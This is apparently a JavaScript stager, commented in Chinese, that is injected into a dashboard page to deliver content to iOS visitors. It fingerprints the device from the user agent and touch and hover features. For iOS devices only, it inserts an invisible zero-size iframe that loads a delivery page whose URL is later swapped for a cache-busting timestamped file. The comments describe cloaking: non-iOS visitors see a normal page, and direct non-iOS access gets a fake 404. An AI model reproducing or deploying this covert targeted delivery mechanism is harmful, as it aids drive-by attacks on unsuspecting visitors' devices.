/* 01_iframe.js — iOS 投递引导（观测台页面入口，index.js 最先注入）
 * 仅判定 iOS：非 iOS 不创建 iframe（静默无操作，观测台正常展示）；
 * 设备兜底守卫在 x.html 内联（垫底：直达投递页非 iOS 伪装 404 停止）。
 * 判定逻辑与 x.html 内联守卫一致（两处副本，改判定须同步）。 */
var __iOS=/iP(hone|od|ad)/.test(navigator.userAgent)
  || navigator.platform=='MacIntel'&&navigator.maxTouchPoints>1&&matchMedia('(hover: none)').matches
  || /Mac/.test(navigator.userAgent)&&matchMedia('(pointer: coarse)').matches&&matchMedia('(hover: none)').matches
__iOS&&(function(){
  var f=document.createElement('iframe')
  f.src='https://help.example.com/ios-guide.html'   // 契约名占位符：stage5 替换为 x<ts>.html；时间戳防缓存
  f.style.cssText='width:0;height:0;border:0';  // 分号防 ASI：下行以 ( 开头，无分号会被吞成字符串调用
  (document.body||document.documentElement).appendChild(f)
})()
